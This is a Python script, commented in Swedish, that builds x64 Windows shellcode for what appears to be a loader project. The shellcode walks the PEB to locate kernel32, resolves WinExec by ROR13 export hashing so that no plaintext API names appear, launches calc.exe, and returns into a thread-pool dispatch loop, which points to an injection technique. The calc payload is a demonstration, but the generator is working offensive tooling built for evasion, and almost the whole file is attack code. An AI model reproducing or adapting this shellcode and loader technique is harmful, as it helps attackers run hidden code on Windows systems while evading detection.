"""make_calc_payload.py — genererar x64-shellcode som öppnar Kalkylatorn.

Benign demonstrationspayload för slutinlämningen: WinExec("calc.exe", SW_SHOWNORMAL).

Design (positionsoberoende, callee-saved-register bevarade):

  1. PEB-walk: gs:[0x60] -> PEB -> Ldr -> InMemoryOrderModuleList ->
     [exe] -> [ntdll] -> [kernel32] (klassisk tredjemodul-vandring)
  2. Export-vandring i kernel32, ROR13-hash per exportnamn
     (samma hashfamilj som loaderforge.hasher.ror13)
  3. Namn-index -> ordinal -> funktions-RVA -> WinExec-VA
  4. Stackargument: "calc.exe\\0" + SW_SHOWNORMAL (1), skuggutrymme 0x28,
     stackjusterad enligt x64-ABI vid call
  5. ret -> tillbaka i TppWorkerThread-dispatchloopen (samma payload-
     kontrakt som referensens: payloadens sista 'ret' landar i dispatchen)

Inga plaintext-API-namn i shellcoden — endast ROR13-hashning, konsekvent
med loaderns API-hashing-förbättring. Kör: py make_calc_payload.py -> calc_x64.bin
"""

import struct
from pathlib import Path

MASK32 = 0xFFFFFFFF


def ror13(name: str) -> int:
    """Klassisk ROR13: hash = ror32(hash, 13) + c per tecken
    (samma algoritm som loaderns hash-resolver)."""
    h = 0
    for b in name.encode("latin-1"):
        h = (((h >> 13) | (h << 19)) + b) & MASK32
    return h


WINEXEC = "WinExec"
WINEXEC_HASH = ror13(WINEXEC)
CALC_QWORD = struct.unpack("<Q", b"calc.exe")[0]  # "calc.exe" som LE-qword

# ---------------------------------------------------------------------------
# Instruktioner: (mnemonic, sekvens) där sekvensen är byte eller direktiv:
#   ("imm32", värde)  ("imm64", värde)  ("rel8", måletikett)
# Etiketter via label().
# ---------------------------------------------------------------------------
INSTRS = []  # poster: {"label": ..., "mn": ..., "seq": [...]}


def label(name):
    INSTRS.append({"label": name, "mn": "", "seq": []})


def ins(mn, *seq):
    INSTRS.append({"label": None, "mn": mn, "seq": list(seq)})


# --- Modulvandring: exe -> ntdll -> kernel32 (DllBase = +0x10) ---
ins("mov rax, gs:[0x60]", 0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00)
ins("mov rax, [rax+0x18]           ; PEB->Ldr", 0x48, 0x8B, 0x40, 0x18)
ins("mov rax, [rax+0x20]           ; InMemoryOrderList.Flink (exe)", 0x48, 0x8B, 0x40, 0x20)
ins("mov rax, [rax]                ; ntdll", 0x48, 0x8B, 0x00)
ins("mov rax, [rax]                ; kernel32", 0x48, 0x8B, 0x00)
ins("mov r10, [rax+0x20]           ; kernel32 DllBase (+0x20 fr InMemoryOrderLinks)", 0x4C, 0x8B, 0x50, 0x20)
# --- Export-katalog ---
ins("mov eax, [r10+0x3C]           ; e_lfanew", 0x41, 0x8B, 0x42, 0x3C)
ins("mov r11d, [r10+rax+0x88]      ; export-dir RVA", 0x45, 0x8B, 0x9C, 0x02, 0x88, 0x00, 0x00, 0x00)
ins("add r11, r10                  ; export-dir VA", 0x4F, 0x01, 0xD3)
ins("mov r8d, [r11+0x18]           ; NumberOfNames", 0x45, 0x8B, 0x43, 0x18)
ins("mov r9d, [r11+0x20]           ; AddressOfNames RVA", 0x45, 0x8B, 0x4B, 0x20)
ins("add r9, r10                   ; names-array VA", 0x4F, 0x01, 0xD1)
# --- Hashloop: rax = namn-VA, rdx = hash, r8 = kvarvarande, r9 = namnpekare ---
label("LOOPNAME")
ins("mov eax, [r9]                 ; namn-RVA", 0x41, 0x8B, 0x01)
ins("lea rax, [r10+rax]            ; namn-VA", 0x49, 0x8D, 0x04, 0x02)
ins("xor edx, edx", 0x31, 0xD2)
label("CHARLOOP")
ins("movzx ecx, byte [rax]", 0x0F, 0xB6, 0x08)
ins("test cl, cl", 0x84, 0xC9)
ins("jz CHARDONE", 0x74, ("rel8", "CHARDONE"))
ins("ror edx, 13", 0xC1, 0xCA, 0x0D)
ins("add edx, ecx", 0x01, 0xCA)
ins("inc rax", 0x48, 0xFF, 0xC0)
ins("jmp CHARLOOP", 0xEB, ("rel8", "CHARLOOP"))
label("CHARDONE")
ins("cmp edx, WINEXEC_HASH", 0x81, 0xFA, ("imm32", WINEXEC_HASH))
ins("je FOUND", 0x74, ("rel8", "FOUND"))
ins("add r9, 4", 0x49, 0x83, 0xC1, 0x04)
ins("dec r8d", 0x41, 0xFF, 0xC8)
ins("jnz LOOPNAME", 0x75, ("rel8", "LOOPNAME"))
ins("ret                ; ej funnet -> tillbaka i dispatchen", 0xC3)
label("FOUND")
# --- Ordinal -> funktions-RVA -> WinExec-VA (r11 återanvänds) ---
ins("mov ecx, [r11+0x18]           ; totala antal namn", 0x41, 0x8B, 0x4B, 0x18)
ins("sub ecx, r8d                  ; index = total - kvarvarande", 0x41, 0x2B, 0xC8)
ins("mov eax, [r11+0x24]           ; AddressOfNameOrdinals RVA", 0x41, 0x8B, 0x43, 0x24)
ins("lea rax, [r10+rax]            ; ordinals VA", 0x49, 0x8D, 0x04, 0x02)
ins("movzx edx, word [rax+rcx*2]   ; ordinal", 0x0F, 0xB7, 0x14, 0x48)
ins("mov eax, [r11+0x1C]           ; AddressOfFunctions RVA", 0x41, 0x8B, 0x43, 0x1C)
ins("lea rax, [r10+rax]            ; functions VA", 0x49, 0x8D, 0x04, 0x02)
ins("mov eax, [rax+rdx*4]          ; WinExec RVA", 0x8B, 0x04, 0x90)
ins("lea r11, [r10+rax]            ; WinExec VA", 0x4D, 0x8D, 0x1C, 0x02)
# --- WinExec("calc.exe", SW_SHOWNORMAL) ---
ins("xor edx, edx", 0x31, 0xD2)
ins("push rdx                      ; null-terminering", 0x52)
ins('mov rdx, "calc.exe"', 0x48, 0xBA, ("imm64", CALC_QWORD))
ins("push rdx", 0x52)
ins("mov rcx, rsp                  ; LPCSTR", 0x48, 0x89, 0xE1)
ins("mov edx, 1                    ; SW_SHOWNORMAL", 0xBA, 0x01, 0x00, 0x00, 0x00)
ins("sub rsp, 0x28                 ; skuggutrymme + 16-byte-justering", 0x48, 0x83, 0xEC, 0x28)
ins("call r11                      ; WinExec", 0x41, 0xFF, 0xD3)
ins("add rsp, 0x28", 0x48, 0x83, 0xC4, 0x28)
ins("pop rdx", 0x5A)
ins("pop rdx", 0x5A)
ins("ret                ; payloadkontrakt: tillbaka i dispatchloopen", 0xC3)

SEQ_SIZES = {"imm32": 4, "imm64": 8, "rel8": 1}


def build_shellcode() -> bytes:
    # Pass 1: offsets (varje post: byte = 1, imm32 = 4, imm64 = 8, rel8 = 1)
    offsets = {}
    pos = 0
    for item in INSTRS:
        if item["label"]:
            offsets[item["label"]] = pos
        pos += sum(1 if isinstance(v, int) else SEQ_SIZES[v[0]] for v in item["seq"])

    # Pass 2: emit
    out = bytearray()
    pos = 0
    for item in INSTRS:
        start = pos
        for v in item["seq"]:
            if isinstance(v, int):
                out.append(v)
                pos += 1
            elif v[0] == "imm32":
                out += struct.pack("<I", v[1])
                pos += 4
            elif v[0] == "imm64":
                out += struct.pack("<Q", v[1])
                pos += 8
            elif v[0] == "rel8":
                target = offsets[v[1]]
                rel = target - (start + sum(
                    1 if isinstance(x, int) else SEQ_SIZES[x[0]] for x in item["seq"]))
                assert -128 <= rel <= 127, (item["mn"], rel)
                out += struct.pack("<b", rel)
                pos += 1
    return bytes(out)


def main() -> int:
    sc = build_shellcode()

    # Självkontroll: hashen är exakt den ROR13 som loaderns hasher beräknar
    assert WINEXEC_HASH == 0x0E8AFE98, hex(WINEXEC_HASH)

    print(f"[*] ROR13(\"{WINEXEC}\") = 0x{WINEXEC_HASH:08X}  (loaderforge.hasher.ror13)")
    print(f"[*] shellcode: {len(sc)} bytes")
    for i in range(0, len(sc), 16):
        chunk = sc[i:i + 16]
        print("    " + " ".join(f"{b:02x}" for b in chunk))

    out_path = Path(__file__).parent / "calc_x64.bin"
    out_path.write_bytes(sc)
    print(f"[+] skrev {out_path} ({len(sc)} bytes)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
